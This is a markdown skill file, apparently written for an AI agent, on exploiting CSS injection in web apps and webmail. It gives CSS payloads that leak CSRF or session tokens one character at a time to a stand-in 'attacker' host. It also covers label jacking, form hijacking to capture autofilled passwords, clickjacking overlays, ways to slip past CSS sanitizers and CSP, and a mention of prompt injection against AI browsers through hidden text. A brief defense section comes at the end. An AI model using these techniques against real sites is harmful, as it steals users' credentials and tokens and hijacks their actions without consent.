---
name: css-injection
description: "Exploit CSS injection and webmail CSS sanitizer gaps to exfiltrate tokens, spoof UI/clicks, hijack forms/labels, and bypass CSP/external-request limits. Use when HTML/CSS injection is possible but script execution is blocked."
---

# CSS injection and exfiltration

Untrusted CSS is dangerous even without JavaScript. It can make external
requests, infer secrets through selectors, alter UI, hijack clicks, and combine
with HTML injection (labels, forms, contenteditable) to steal credentials.

Related skills: `xss-exploitation`, `xss-filter-evasion`, `xss-header-and-cache`.

## 1. Capabilities of CSS injection

- Load external resources with `url(...)`, `@import`, `background-image`,
  `list-style-image`, `border-image`, `@font-face src`, etc.
- Leak attribute values via attribute selectors and conditional requests:
  ```css
  input[value^="a"] { background-image: url(//attacker/?p=a); }
  ```
  Enumerate tokens character-by-character (prefix matching), then stitch
  overlapping windows.
- Leak inline styles/attributes with `attr()` (modern CSS) or `-webkit-image-set(attr(...))`
  in Safari beta, where attribute values become URLs.
- Use `:before`/`:after` `content` to spoof text/UI; they inherit click events of
  their host element.
- Hide/show/overlay content, redefine layout, and create convincing phishing UIs.
- Use CSS conditionals (`@container`, `@supports`, `:has()`,
  `@media` queries, `:nth-child`) to exfiltrate state/data.
- `@import` can load attacker CSS and chain conditions.

## 2. HTML + CSS UI/click attacks

- **Label jacking**: if `<label for=target>` is allowed, clicking attacker text
  clicks an element with that id anywhere on the host page (buttons, inputs,
  toggles). Find targets:
  ```js
  document.querySelectorAll('input[id],button[id],select[id],textarea[id]')
  ```
  Can trigger sensitive UI actions (e.g., Outlook ribbon/pin buttons, account
  toggles) without JS.
- **Form hijacking**: inject form elements / `formaction` / hidden inputs to
  send data to an attacker (if `form-action` allows); password managers may
  autofill injected fields.
- **contenteditable paste attacks**: allowing `contenteditable` lets a victim
  paste attacker CSS/HTML into a trusted page. In Firefox, pasted CSS can
  exfiltrate hex tokens via attribute selectors/`attr()`; combine with token
  stitching (overlapping 3-char windows) to reconstruct a full token.
- **Clickjacking/overlays**: transparent links/buttons over trusted UI; labels
  and pseudo-elements can hide the attacker origin.

## 3. CSS exfiltration techniques

### Blind token extraction

If a token (CSRF, session, reset token) appears in an attribute or input value:

```css
input[name="csrf"][value^="a"] { background: url(https://attacker/?c=a); }
```

Make requests for each possible next character. For long tokens, use
`@import`/conditional rules or overlapping 3-character windows to reduce requests
and reconstruct order.

### Inline style / attribute exfil

- `attr(data-secret)` can be used in CSS `content`, but historically could not
  produce URLs; research found Safari beta allowed
  `background-image: -webkit-image-set(attr(data-image))`, causing a request
  with the attribute value.
- Slonser's `attr()` research in Chrome showed CSS can read attributes; check
  target browser support.
- Inline style exfiltration uses chained CSS conditionals to leak data from
  style attributes.

### External request bypasses

CSS sanitizers often try to block `url()`/`@import` with regexes. Bypass with:

- CSS syntax quirks: escapes, comments, whitespace, newlines, `@import` string
  forms, `url()` quoting, Unicode/control chars, nested functions.
- Image proxy bypasses: use the app's image proxy/CDN to fetch external URLs or
  leak via redirects; different parsers/proxies may normalize URLs differently.
- `@font-face`/`src: url(...)`, `cursor: url(...)`, `list-style`, `filter`,
  `shape-outside`, `mask-image`, `background` shorthands.
- Link header CSS injection in Firefox (`Link: <data:text/css,...>`), see
  `xss-header-and-cache`.

## 4. Webmail/CSS sanitizer specifics (2026 research)

Webmail clients render untrusted HTML/CSS in trusted UI. Areas to test:

- Allowed CSS properties/HTML tags/attributes (labels, forms, media, `style`
  attributes, `@import`).
- Sanitizer/parser discrepancies: CSS mutation, HTML mutation, browser-specific
  parsing (Safari/Firefox/Chrome).
- `:before`/`:after` content spoofing; AI-browser prompt injection via hidden
  text.
- Image proxy behavior and tracking (when email is viewed, IP disclosure).
- Paste-to-draft behaviors (attacker CSS in pasted content; contenteditable).
- HTML-only keyloggers and browser keylogger behaviors when CSS is allowed.

Use the Frag tool (PortSwigger Research) for CSS token exfiltration and
stitching overlapping windows.

## 5. Defense

- Do not allow untrusted CSS; if unavoidable, use a strict sanitizer/allowlist
  and reject `url()`, `@import`, `attr()` in URLs, external resources, and
  dangerous properties.
- Isolate untrusted content in a sandboxed iframe with a different origin; do
  not render email HTML in the app's main origin.
- Restrict `img-src`/`style-src`/`font-src`/`connect-src` via CSP and use image
  proxies that strip untrusted URLs.
- Strip/neutralize `label for`, `form`, `formaction`, `contenteditable`,
  `meta refresh`, and dangerous attributes from sanitized content.
- Keep sanitizer libraries updated; test parser differentials and mutation
  cases.
